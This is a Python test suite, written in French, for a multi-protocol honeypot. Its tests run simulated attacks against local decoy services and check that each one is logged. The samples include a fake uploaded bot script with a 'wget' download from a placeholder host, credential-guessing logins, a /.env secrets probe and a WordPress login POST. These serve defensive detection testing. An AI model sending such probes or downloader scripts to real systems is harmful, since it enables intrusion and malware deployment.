"""Tests d'intégration : on simule de vraies attaques sur les sockets puis on vérifie le journal JSONL.

Deux modes :
- par défaut : les leurres sont démarrés dans le processus de test, sur des ports libres.
- HONEYPOT_EXTERNAL=1 : on attaque un honeypot déjà lancé (ex: `docker compose up`) via les ports
  publiés (HOST_PORT_* ou valeurs par défaut) et on relit ./logs/events.jsonl.
"""
import ftplib
import http.client
import json
import os
import socket
import threading
import time
from pathlib import Path

import paramiko
import pytest

from src.core.multiplexeur import demarrer_multiplexeur
from src.main import construire_handlers
from src.services.honeypot_ftp import demarrer_honeypot_ftp
from src.services.honeypot_generique import demarrer_service_texte
from src.services.honeypot_http import demarrer_honeypot_http
from src.services.honeypot_mysql import demarrer_honeypot_mysql
from src.services.honeypot_redis import demarrer_honeypot_redis
from src.services.honeypot_ssh import demarrer_honeypot_ssh

HOTE = "127.0.0.1"
EXTERNE = os.getenv("HONEYPOT_EXTERNAL") == "1"
TIMEOUT_TEST = 2


def port_libre():
    with socket.socket() as s:
        s.bind((HOTE, 0))
        return s.getsockname()[1]


def attendre_port(port, delai=5):
    fin = time.time() + delai
    while time.time() < fin:
        try:
            with socket.create_connection((HOTE, port), timeout=0.5):
                return
        except OSError:
            time.sleep(0.05)
    raise RuntimeError(f"le port {port} ne répond pas")


def lancer(cible, **kwargs):
    threading.Thread(target=cible, kwargs=kwargs, daemon=True).start()


class Honeypot:
    def __init__(self, ports, journal):
        self.ports = ports
        self.journal = Path(journal)

    def evenements(self):
        if not self.journal.exists():
            return []
        return [json.loads(l) for l in self.journal.read_text(encoding="utf-8").splitlines() if l.strip()]

    def attendre_evenement(self, condition, delai=5):
        #le serveur logue parfois juste après avoir répondu : on interroge le journal jusqu'au délai
        fin = time.time() + delai
        while time.time() < fin:
            for e in self.evenements():
                if condition(e):
                    return e
            time.sleep(0.1)
        pytest.fail(f"événement attendu absent du journal : {self.evenements()}")


@pytest.fixture(scope="module")
def honeypot(tmp_path_factory):
    if EXTERNE:
        defauts = {"ftp": 21, "ssh": 22, "http": 80, "redis": 6379, "mysql": 3306, "mux": 9000,
                   "telnet": 23, "rdp": 3389, "postgresql": 5432}
        ports = {k: int(os.getenv(f"HOST_PORT_{k.upper()}", v)) for k, v in defauts.items()}
        journal = os.getenv("LOG_FILE", "logs/events.jsonl")
        return Honeypot(ports, journal)

    journal = tmp_path_factory.mktemp("logs") / "events.jsonl"
    os.environ["LOG_FILE"] = str(journal)
    os.environ["SSH_SANDBOX"] = "simulate"
    os.environ["SSH_HOST_KEY"] = str(tmp_path_factory.mktemp("data") / "ssh_host_rsa_key")
    #timeout court pour pouvoir tester la coupure des clients muets
    os.environ["TIMEOUT_CLIENT"] = str(TIMEOUT_TEST)
    ports = {k: port_libre() for k in ("ftp", "ssh", "http", "redis", "mysql", "mux", "telnet", "rdp", "postgresql")}

    lancer(demarrer_honeypot_ftp, hote=HOTE, port=ports["ftp"])
    lancer(demarrer_honeypot_ssh, hote=HOTE, port=ports["ssh"])
    lancer(demarrer_honeypot_http, hote=HOTE, port=ports["http"])
    lancer(demarrer_honeypot_redis, hote=HOTE, port=ports["redis"])
    lancer(demarrer_honeypot_mysql, hote=HOTE, port=ports["mysql"])
    for nom in ("TELNET", "RDP", "POSTGRESQL"):
        lancer(demarrer_service_texte, nom_service=nom, hote=HOTE, port=ports[nom.lower()])
    lancer(
        demarrer_multiplexeur,
        handlers=construire_handlers(), hote=HOTE, port=ports["mux"], defaut="FTP", delai_detection=0.5,
    )
    for p in ports.values():
        attendre_port(p)
    yield Honeypot(ports, journal)
    for variable in ("LOG_FILE", "SSH_HOST_KEY", "TIMEOUT_CLIENT"):
        os.environ.pop(variable, None)


def test_attaque_ftp_est_journalisee(honeypot):
    ftp = ftplib.FTP()
    ftp.connect(HOTE, honeypot.ports["ftp"], timeout=5)
    ftp.login("admin", "motdepasse_ftp_test")
    ftp.quit()

    e = honeypot.attendre_evenement(lambda e: e["protocole"] == "FTP_AUTH" and e["donnees"].get("pass") == "motdepasse_ftp_test")
    assert e["ip_source"] == "127.0.0.1"
    assert isinstance(e["port_source"], int)


def test_attaque_ssh_identifiants_et_commande(honeypot):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOTE, honeypot.ports["ssh"], username="root", password="ssh_pass_test",
                   allow_agent=False, look_for_keys=False, timeout=10)
    canal = client.invoke_shell()
    canal.settimeout(5)
    canal.recv(1024)  #bannière + prompt
    canal.send("whoami\n")
    time.sleep(0.5)
    reponse = canal.recv(1024).decode(errors="ignore")
    client.close()

    assert "root" in reponse
    honeypot.attendre_evenement(
        lambda e: e["protocole"] == "SSH_AUTH" and e["donnees"] == {"nom_utilisateur": "root", "mot_de_passe": "ssh_pass_test"}
    )
    honeypot.attendre_evenement(lambda e: e["protocole"] == "SSH_CMD" and e["donnees"]["commande"] == "whoami")


def test_attaque_http_scan_env(honeypot):
    conn = http.client.HTTPConnection(HOTE, honeypot.ports["http"], timeout=5)
    conn.request("GET", "/.env")
    corps = conn.getresponse().read().decode()
    conn.close()

    assert "DB_PASS=" in corps
    honeypot.attendre_evenement(lambda e: e["protocole"] == "HTTP" and e["donnees"]["chemin"] == "/.env")


def test_attaque_redis_ping(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["redis"]), timeout=5) as s:
        s.sendall(b"PING\r\n")
        assert s.recv(64) == b"+PONG\r\n"
    honeypot.attendre_evenement(lambda e: e["protocole"] == "REDIS_CMD" and "PING" in e["donnees"]["commande"])


def test_attaque_mysql_login(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["mysql"]), timeout=5) as s:
        assert b"5.7.40-log" in s.recv(256)
        s.sendall(b"\x20\x00\x00\x01\x85\xa6\x3f\x20root\x00")
        assert b"Access denied" in s.recv(256)
    honeypot.attendre_evenement(lambda e: e["protocole"] == "MYSQL_AUTH" and "726f6f74" in e["donnees"]["charge_utile_hex"])


# ---------- multiplexeur (payload detection) ----------

def test_multiplexeur_aiguille_http(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["mux"]), timeout=5) as s:
        s.sendall(b"GET /wp-login.php HTTP/1.1\r\nHost: x\r\n\r\n")
        assert b"WordPress" in s.recv(4096)
    honeypot.attendre_evenement(
        lambda e: e["protocole"] == "MUX_DETECTION" and e["donnees"]["protocole_detecte"] == "HTTP" and e["donnees"]["methode"] == "payload"
    )


def test_multiplexeur_aiguille_redis(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["mux"]), timeout=5) as s:
        s.sendall(b"*1\r\n$4\r\nPING\r\n")
        assert s.recv(64) == b"+PONG\r\n"
    honeypot.attendre_evenement(lambda e: e["protocole"] == "MUX_DETECTION" and e["donnees"]["protocole_detecte"] == "REDIS")


def test_multiplexeur_client_muet_bascule_sur_defaut(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["mux"]), timeout=5) as s:
        assert s.recv(64).startswith(b"220 ")
    honeypot.attendre_evenement(
        lambda e: e["protocole"] == "MUX_DETECTION" and e["donnees"]["methode"] == "defaut_client_muet"
    )


def test_multiplexeur_protocole_inconnu_est_capture(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["mux"]), timeout=5) as s:
        s.sendall(b"\x01\x02\x03payload-bizarre")
    honeypot.attendre_evenement(lambda e: e["protocole"] == "RAW_INCONNU")


# ---------- non-régression : problèmes trouvés par la campagne d'attaques (rapport de tests du 02/12/2026) ----------

def test_ssh_banniere_ne_trahit_pas_paramiko(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["ssh"]), timeout=5) as s:
        banniere = s.recv(256)
    assert banniere.startswith(b"SSH-2.0-OpenSSH")
    assert b"paramiko" not in banniere.lower()


def test_ssh_frappe_caractere_par_caractere(honeypot):
    #un vrai client ssh envoie chaque touche séparément : la commande ne doit être traitée qu'à l'appui sur Entrée
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOTE, honeypot.ports["ssh"], username="humain", password="x",
                   allow_agent=False, look_for_keys=False, timeout=10)
    canal = client.invoke_shell()
    canal.settimeout(5)
    time.sleep(0.3)
    canal.recv(1024)
    recu = b""
    for caractere in "hostname\r":
        canal.send(caractere)
        time.sleep(0.05)
    time.sleep(0.5)
    recu = canal.recv(4096)
    client.close()

    assert b"hostname" in recu  #écho des caractères tapés
    assert b"server" in recu    #réponse du faux shell
    honeypot.attendre_evenement(lambda e: e["protocole"] == "SSH_CMD" and e["donnees"]["commande"] == "hostname")
    assert not [e for e in honeypot.evenements() if e["protocole"] == "SSH_CMD" and e["donnees"]["commande"] in ("h", "o")]


def test_ssh_exec_direct(honeypot):
    #équivalent de : ssh root@hote 'uname -a'
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOTE, honeypot.ports["ssh"], username="bot", password="bot",
                   allow_agent=False, look_for_keys=False, timeout=10)
    _, sortie, _ = client.exec_command("uname -a", timeout=5)
    texte = sortie.read().decode()
    client.close()
    assert "Linux server" in texte
    honeypot.attendre_evenement(
        lambda e: e["protocole"] == "SSH_CMD" and e["donnees"] == {"commande": "uname -a", "mode": "exec"}
    )


def test_ftp_upload_complet_avec_vrai_client(honeypot):
    import hashlib
    import io
    contenu = b"#!/bin/sh\nwget http://exemple.invalid/bot\n"
    ftp = ftplib.FTP()
    ftp.connect(HOTE, honeypot.ports["ftp"], timeout=5)
    ftp.login("pirate", "mdp_upload")
    ftp.storbinary("STOR bot.sh", io.BytesIO(contenu))
    ftp.quit()
    honeypot.attendre_evenement(
        lambda e: e["protocole"] == "FTP_AUTH" and e["donnees"] == {"utilisateur": "pirate", "pass": "mdp_upload"}
    )
    honeypot.attendre_evenement(
        lambda e: e["protocole"] == "FTP_FICHIER" and e["donnees"]["sha256"] == hashlib.sha256(contenu).hexdigest()
    )


def test_ftp_commandes_dans_un_seul_paquet_et_refus_avant_login(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["ftp"]), timeout=5) as s:
        s.recv(1024)
        s.sendall(b"PWD\r\n")
        assert s.recv(1024).startswith(b"530")
        s.sendall(b"USER u\r\nPASS mdp_pipeline\r\n")
        time.sleep(0.3)
        assert b"230" in s.recv(1024)
    honeypot.attendre_evenement(lambda e: e["protocole"] == "FTP_AUTH" and e["donnees"]["pass"] == "mdp_pipeline")


def test_http_post_en_deux_paquets(honeypot):
    #comme curl / un navigateur : en-têtes puis corps séparément
    corps = b"log=admin&pwd=MotDePasseWP"
    with socket.create_connection((HOTE, honeypot.ports["http"]), timeout=5) as s:
        s.sendall(b"POST /wp-login.php HTTP/1.1\r\nHost: x\r\nUser-Agent: BotTest/1.0\r\n"
                  b"Content-Length: " + str(len(corps)).encode() + b"\r\n\r\n")
        time.sleep(0.3)
        s.sendall(corps)
        assert b"200 OK" in s.recv(4096)
    e = honeypot.attendre_evenement(lambda e: e["protocole"] == "HTTP" and e["donnees"]["payload"] == corps.decode())
    assert e["donnees"]["user_agent"] == "BotTest/1.0"


def test_http_fausse_cle_aws_n_est_pas_celle_de_la_doc(honeypot):
    conn = http.client.HTTPConnection(HOTE, honeypot.ports["http"], timeout=5)
    conn.request("GET", "/.env")
    corps = conn.getresponse().read().decode()
    conn.close()
    assert "AKIA" in corps and "AKIAIOSFODNN7EXAMPLE" not in corps


def test_redis_casse_conservee_et_premier_mot(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["redis"]), timeout=5) as s:
        s.sendall(b"*2\r\n$4\r\nAUTH\r\n$12\r\nMonMdpSecret\r\n")
        assert s.recv(64) == b"+OK\r\n"
        s.sendall(b"SET cle INFORMATIONS\r\n")
        assert s.recv(64) == b"+OK\r\n"  #avant : renvoyait la réponse de INFO
    honeypot.attendre_evenement(lambda e: e["protocole"] == "REDIS_CMD" and e["donnees"]["commande"] == "AUTH MonMdpSecret")


def test_mysql_vrai_client(honeypot):
    pymysql = pytest.importorskip("pymysql")
    with pytest.raises(pymysql.err.OperationalError) as erreur:
        pymysql.connect(host=HOTE, port=honeypot.ports["mysql"], user="root", password="mysql_pass",
                        connect_timeout=5, read_timeout=5)
    assert erreur.value.args[0] == 1045  #Access denied, et non plus "Lost connection"
    honeypot.attendre_evenement(lambda e: e["protocole"] == "MYSQL_AUTH" and e["donnees"].get("utilisateur") == "root")


def test_rdp_banniere_binaire_intacte(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["rdp"]), timeout=5) as s:
        s.sendall(b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00")
        recu = s.recv(256)
    assert recu == b"\x03\x00\x00\x13\x0e\xd0\x00\x00\x12\x34\x00\x02\x09\x08\x00\x00\x00\x00\x00"


def test_postgresql_longueur_coherente(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["postgresql"]), timeout=5) as s:
        s.sendall(b"\x00\x00\x00\x08\x04\xd2\x16\x2f")
        recu = s.recv(512)
    assert recu[:1] == b"E"
    assert int.from_bytes(recu[1:5], "big") == len(recu) - 1


@pytest.mark.skipif(EXTERNE, reason="dépend du TIMEOUT_CLIENT réglé par la fixture locale")
def test_client_muet_coupe_apres_timeout_et_journalise(honeypot):
    with socket.create_connection((HOTE, honeypot.ports["telnet"]), timeout=10) as s:
        s.recv(1024)
        s.sendall(b"admin_muet\r\n")
        s.recv(1024)
        debut = time.time()
        #le client ne dit plus rien : le serveur doit couper au bout de TIMEOUT_CLIENT
        assert s.recv(1024) == b""
        assert time.time() - debut < TIMEOUT_TEST + 2
    honeypot.attendre_evenement(
        lambda e: e["protocole"] == "TELNET" and any("admin_muet" in x for x in e["donnees"]["charge_utile"])
    )
